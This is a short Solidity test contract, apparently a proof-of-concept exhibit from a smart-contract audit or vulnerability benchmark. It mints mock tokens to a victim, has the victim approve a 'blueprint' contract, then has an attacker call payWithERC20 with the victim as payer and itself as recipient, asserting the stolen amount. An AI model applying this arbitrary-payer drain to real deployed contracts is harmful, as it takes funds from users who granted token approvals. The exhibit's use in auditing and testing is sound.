// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_526_L06_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xCAFE);
    uint256 internal constant AMOUNT = 100e18;

    function _setup() private {
        mockToken.mint(victim, AMOUNT);
        vm.prank(victim);
        mockToken.approve(address(blueprint), AMOUNT);
    }

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);

        _setup();

        uint256 beforeBal = mockToken.balanceOf(attacker);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), AMOUNT, victim, attacker);

        uint256 afterBal = mockToken.balanceOf(attacker);
        assertEq(afterBal - beforeBal, AMOUNT, "attacker did not gain victim funds");
    }
}
